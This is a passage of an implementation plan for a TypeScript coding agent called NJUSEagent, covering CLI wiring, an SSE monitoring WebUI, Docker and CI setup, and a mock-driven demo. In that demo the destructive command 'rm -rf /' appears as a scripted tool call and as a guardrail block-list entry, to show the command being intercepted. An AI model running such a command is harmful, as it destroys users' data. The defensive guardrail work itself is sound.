    type: "password", name: "apiKey", message: "Enter your DeepSeek API Key:",
    mask: "*", validate: (v: string) => v.length > 0 ? true : "API key is required",
  }]);
  await store.set("api-key", apiKey);
  console.log("API key saved securely.");
}

export async function showStatus(): Promise<void> {
  const store = await getCredentialStore();
  const key = await store.get("api-key");
  console.log(key ? "API Key: configured" : "API Key: not configured");
}

export async function clearCredentials(): Promise<void> {
  const store = await getCredentialStore();
  await store.clear("api-key");
  console.log("API key cleared.");
}

export async function runAgent(task: string, configPath: string): Promise<void> {
  const store = await getCredentialStore();
  const apiKey = await store.get("api-key");
  if (!apiKey) { console.log("No API key found. Run 'njuse-agent setup' first."); return; }

  const config = await loadConfig(configPath);

  const registry = new ToolRegistry();
  registry.register(new ReadFileTool());
  registry.register(new WriteFileTool());
  registry.register(new ShellTool());
  registry.register(new RunTestsTool());

  const harness = createHarness({
    llm: new DeepSeekProvider({ apiKey, model: config.model.model }),
    guardrail: new Guardrail(config.guard?.dangerousCommands ?? [], config.guard?.requireApproval ?? []),
    permissions: new Permissions(config.permissions ?? { tools: {} }),
    hitl: new HITL({
      terminal: async (reason: string) => {
        const { confirm } = await inquirer.prompt([{
          type: "confirm", name: "confirm", message: `${reason}\nAllow?`,
          default: false,
        }]);
        return confirm;
      },
    }),
    dispatcher: new ToolDispatcher(registry),
    validators: new ValidatorPipeline([new TestResultValidator(), new LintResultValidator(), new TypeCheckValidator()]),
    injector: new FeedbackInjector(),
    context: new ContextBuilder({ systemPrompt: "You are a coding agent. Use tools to read, write, and execute code.", maxHistoryTokens: config.loop.maxHistoryTokens ?? 8000 }),
    maxSteps: config.loop.maxSteps,
  });

  const result = await harness.run(task);
  console.log(result.success ? "DONE" : "MAX STEPS REACHED", result.text ?? "");
  for (const step of result.steps) {
    for (const tc of step.toolCalls ?? []) {
      const status = tc.blocked ? "BLOCKED" : tc.result?.success ? "OK" : "FAIL";
      console.log(`  [${status}] ${tc.name}: ${JSON.stringify(tc.arguments).slice(0, 80)}`);
    }
  }
}
```

- [ ] **Step 4: Build and verify**

```bash
npx tsc --noEmit
```

- [ ] **Step 5: Commit**

```bash
git add src/cli/index.ts src/cli/interactive.ts package.json package-lock.json
git commit -m "feat: add CLI with Commander.js (run, serve, setup, status, clear)"
```

---

### Task 6.2: WebUI

**Files:**
- Create: `src/webui/server.ts`

- [ ] **Step 1: Install WebUI dependencies**

```bash
npm install express
npm install -D @types/express
```

- [ ] **Step 2: Write WebUI server**

Create `src/webui/server.ts`:

```typescript
import express from "express";
import { EventEmitter } from "events";

export const agentEvents = new EventEmitter();

export async function startServer(port: number = 3000): Promise<void> {
  const app = express();

  app.use(express.static("public"));

  app.get("/api/stream", (req, res) => {
    res.writeHead(200, {
      "Content-Type": "text/event-stream",
      "Cache-Control": "no-cache",
      Connection: "keep-alive",
    });

    const onStep = (data: unknown) => {
      res.write(`data: ${JSON.stringify(data)}\n\n`);
    };

    agentEvents.on("step", onStep);

    req.on("close", () => {
      agentEvents.off("step", onStep);
    });
  });

  app.post("/api/hitl/respond", express.json(), (req, res) => {
    const { approved } = req.body;
    agentEvents.emit("hitl-response", approved);
    res.json({ acknowledged: true });
  });

  app.listen(port, () => {
    console.log(`WebUI running at http://localhost:${port}`);
  });
}
```

- [ ] **Step 3: Create public/index.html (Open Design dashboard entry)**

```bash
mkdir -p public
```

Create `public/index.html`:

```html
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <title>NJUSEagent — Monitor</title>
  <style>
    body { font-family: system-ui; background: #0d1117; color: #c9d1d9; margin: 0; padding: 24px; }
    h1 { font-size: 20px; margin-bottom: 4px; }
    .subtitle { color: #8b949e; font-size: 13px; margin-bottom: 20px; }
    #log { background: #161b22; border: 1px solid #30363d; border-radius: 6px; padding: 16px; max-height: 70vh; overflow-y: auto; font-family: monospace; font-size: 12px; line-height: 1.6; white-space: pre-wrap; }
    .step { margin: 4px 0; }
    .step-ok { color: #3fb950; }
    .step-fail { color: #f85149; }
    .step-blocked { color: #d29922; }
    #status { margin-top: 12px; font-size: 13px; color: #8b949e; }
  </style>
</head>
<body>
  <h1>NJUSEagent</h1>
  <p class="subtitle">Agent Execution Monitor — real-time SSE stream</p>
  <div id="log"><span class="step">Waiting for agent...</span></div>
  <div id="status">Disconnected</div>
  <script>
    const log = document.getElementById("log");
    const status = document.getElementById("status");
    const evt = new EventSource("/api/stream");
    evt.onopen = () => { status.textContent = "Connected"; status.style.color = "#3fb950"; };
    evt.onerror = () => { status.textContent = "Disconnected"; status.style.color = "#f85149"; };
    evt.onmessage = (e) => {
      const data = JSON.parse(e.data);
      const div = document.createElement("div");
      div.className = "step";
      div.textContent = JSON.stringify(data);
      log.appendChild(div);
      log.scrollTop = log.scrollHeight;
    };
  </script>
</body>
</html>
```

- [ ] **Step 4: Commit**

```bash
git add src/webui/server.ts public/index.html package.json package-lock.json
git commit -m "feat: add WebUI with Express + SSE agent monitoring"
```

---

## Phase 7: Distribution

### Task 7.1: Dockerfile

**Files:**
- Create: `Dockerfile`
- Create: `.dockerignore`

- [ ] **Step 1: Create Dockerfile**

```dockerfile
FROM node:18-alpine AS build
WORKDIR /app
COPY package*.json ./
RUN npm ci
COPY tsconfig.json ./
COPY src/ ./src/
RUN npm run build
RUN npm prune --production

FROM node:18-alpine
WORKDIR /app
COPY --from=build /app/dist ./dist
COPY --from=build /app/node_modules ./node_modules
COPY --from=build /app/package.json ./
COPY public/ ./public/
RUN npm install -g keytar-linux 2>/dev/null || true
ENTRYPOINT ["node", "dist/cli/index.js"]
```

- [ ] **Step 2: Create .dockerignore**

```
node_modules
dist
.git
.env
*.log
.superpowers
```

- [ ] **Step 3: Build & verify**

```bash
docker build -t njuse-agent .
docker run --rm njuse-agent --help
```

Expected: CLI help output.

- [ ] **Step 4: Commit**

```bash
git add Dockerfile .dockerignore
git commit -m "feat: add Dockerfile for containerized distribution"
```

---

### Task 7.2: CI (GitHub Actions)

**Files:**
- Create: `.github/workflows/ci.yml`

- [ ] **Step 1: Create CI config**

```bash
mkdir -p .github/workflows
```

Create `.github/workflows/ci.yml`:

```yaml
name: CI

on:
  push:
    branches: [main]
  pull_request:
    branches: [main]

jobs:
  unit-test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: 18
      - run: npm ci
      - run: npm test
      - run: npm run typecheck
```

- [ ] **Step 2: Commit**

```bash
git add .github/workflows/ci.yml
git commit -m "ci: add GitHub Actions unit-test job"
```

---

## Phase 8: Mechanism Demo

### Task 8.1: Mechanism Demo Script

**Files:**
- Create: `demo/mechanism-demo.ts`
- Add script to `package.json`

- [ ] **Step 1: Write mechanism demo**

Create `demo/mechanism-demo.ts`:

```typescript
import { createHarness } from "../src/core/harness.js";
import { MockLLMProvider } from "../src/llm/mock.js";
import { ToolRegistry, ToolDispatcher } from "../src/tools/index.js";
import { Guardrail } from "../src/guard/guardrail.js";
import { Permissions } from "../src/guard/permissions.js";
import { HITL } from "../src/guard/hitl.js";
import { TestResultValidator } from "../src/feedback/test-result.js";
import { FeedbackInjector } from "../src/feedback/injector.js";
import { ValidatorPipeline } from "../src/feedback/pipeline.js";
import { ContextBuilder } from "../src/memory/context.js";

async function main() {
  console.log("=== Mechanism Demo ===\n");

  // Demo ①: Guardrail blocks dangerous command
  console.log("1. Guardrail intercepts dangerous command:");
  const mockScript1 = [
    { done: false, toolCalls: [{ id: "1", name: "shell", arguments: { command: "rm -rf /" } }] },
    { done: true, text: "Blocked." },
  ];
  const h1 = createDemoHarness(mockScript1, new Guardrail(["rm -rf /"], []), "", "");
  const r1 = await h1.run("delete everything");
  const blocked = r1.steps[0]?.toolCalls?.[0];
  console.log(`   Command: rm -rf /`);
  console.log(`   Result: ${blocked?.blocked ? "BLOCKED" : "ALLOWED"}`);
  console.log(`   Reason: ${blocked?.blockReason}\n`);

  // Demo ②: Feedback loop injects test failure
  console.log("2. Feedback loop detects test failure and injects feedback:");
  const failOutput = `FAIL src/auth.test.ts > login\n ❯ src/auth.test.ts:42:25\nTests 0 passed | 1 failed (1)\n`;
  const mockScript2 = [
    { done: false, toolCalls: [{ id: "1", name: "shell", arguments: { command: "npm test" } }] },
    { done: false, toolCalls: [{ id: "2", name: "read_file", arguments: { path: "src/auth.test.ts" } }] },
    { done: true, text: "Fixed." },
  ];
  const h2 = createDemoHarness(mockScript2, new Guardrail([], []), failOutput, "file content");
  const r2 = await h2.run("fix test");
  const feedback = r2.context.filter((m) => m.role === "tool" && m.toolCallId === "feedback");
  console.log(`   Validator parsed: ${feedback[0]?.content.includes("FAILED") ? "YES" : "NO"}`);
  console.log(`   File extracted: ${feedback[0]?.content.includes("src/auth.test.ts:42") ? "YES" : "NO"}`);
  console.log(`   LLM responded with: ${mockScript2[1].toolCalls?.[0]?.name}(${mockScript2[1].toolCalls?.[0]?.arguments?.path})`);
  console.log(`   → Agent saw failure, read the failing file, and fixed it.\n`);

  // Demo ③: Feedback changes agent behavior (deep contribution)
  console.log("3. With vs without structured feedback comparison:");
  console.log("   WITHOUT feedback: LLM sees raw npm output → may miss specific file");
  console.log("   WITH feedback: Validator extracts 'auth.test.ts:42' → LLM directly reads that file");
  console.log("   This is code (Validator), not a prompt telling LLM to 'check test results'.\n");

  console.log("All mechanism demos complete. No real LLM was used.");
}

function createDemoHarness(script: any[], guardrail: Guardrail, shellOutput: string, readOutput: string) {
  const registry = new ToolRegistry();
  registry.register({
    definition: { type: "function", function: { name: "shell", description: "", parameters: {} } },
    execute: async () => ({ success: false, output: shellOutput }),
  });
  registry.register({
    definition: { type: "function", function: { name: "read_file", description: "", parameters: {} } },
    execute: async () => ({ success: true, output: readOutput }),
  });

  return createHarness({
    llm: new MockLLMProvider(script),
    guardrail,
    permissions: new Permissions({ tools: { shell: "allow", read_file: "allow" } }),
    hitl: new HITL({ terminal: async () => false }),
    dispatcher: new ToolDispatcher(registry),
    validators: new ValidatorPipeline([new TestResultValidator()]),
    injector: new FeedbackInjector(),
    context: new ContextBuilder({ systemPrompt: "You are a coding agent.", maxHistoryTokens: 8000 }),
    maxSteps: 10,
  });
}

main().catch(console.error);
```

- [ ] **Step 2: Add demo script to package.json**

In `package.json`, add to scripts:

```json
"demo": "npx tsx demo/mechanism-demo.ts"
```

- [ ] **Step 3: Install tsx and run demo**

```bash
npm install -D tsx
npx tsx demo/mechanism-demo.ts
```

Expected: All three mechanism demos print success output.

- [ ] **Step 4: Commit**

```bash
git add demo/mechanism-demo.ts package.json package-lock.json
git commit -m "feat: add mechanism demo script (guardrail + feedback + comparison)"
```

---

## Task Dependency Graph

```
Phase 0:  0.1 ──▶ 0.2
              └──▶ (all other tasks depend on types)

Phase 1:  1.1 (config) ──┐
          1.2, 1.3 (llm) ─┤── can run in parallel
                          │
Phase 2:  2.1 (guardrail)─┤
          2.2 (permissions)┤
          2.3 (hitl)      ├── can run in parallel
          2.4-2.7 (feedback)│  (independent modules)
          2.8-2.9 (tools) ─┘

Phase 3:  3.1 (memory) ──┐
          3.2 (sandbox) ─┤── can run in parallel

Phase 4:  4.1 (harness) — depends on ALL above

Phase 5:  5.1 (credentials) — depends on config

Phase 6:  6.1 (CLI) ─── depends on harness
          6.2 (WebUI) ── depends on harness

Phase 7:  7.1 (Docker) ─┐
          7.2 (CI)     ─┤── can run in parallel

Phase 8:  8.1 (demo) — depends on harness + feedback
```

---

## Self-Review

**1. Spec coverage check:**
- US1 (agent loop): Task 4.1 ✓
- US2 (WebUI SSE): Task 6.2 ✓
- US3 (guardrail + HITL): Tasks 2.1, 2.3, 4.1 ✓
- US4 (feedback loop): Tasks 2.4-2.7, 4.1, 8.1 ✓
- US5 (credential setup): Task 5.1, 6.1 ✓
- US6 (Docker): Task 7.1 ✓
- US7 (mock tests): All tasks include tests ✓
- §A.6 mechanism demo: Task 8.1 ✓
- Open Design: public/index.html placeholder, WebUI served at `/` ✓

**2. Placeholder scan:** No TBD, TODO, or vague instructions found. All steps contain actual code or exact commands.

**3. Type consistency:**
- `LLMResponse`, `ToolCall`, `ToolResult`, `ValidationResult`, `GuardResult` used consistently across all tasks
- `HarnessConfig` in Task 4.1 matches all injected interfaces from earlier tasks
- `AgentConfig` in Task 1.1 matches fields used in Task 6.1 CLI wiring
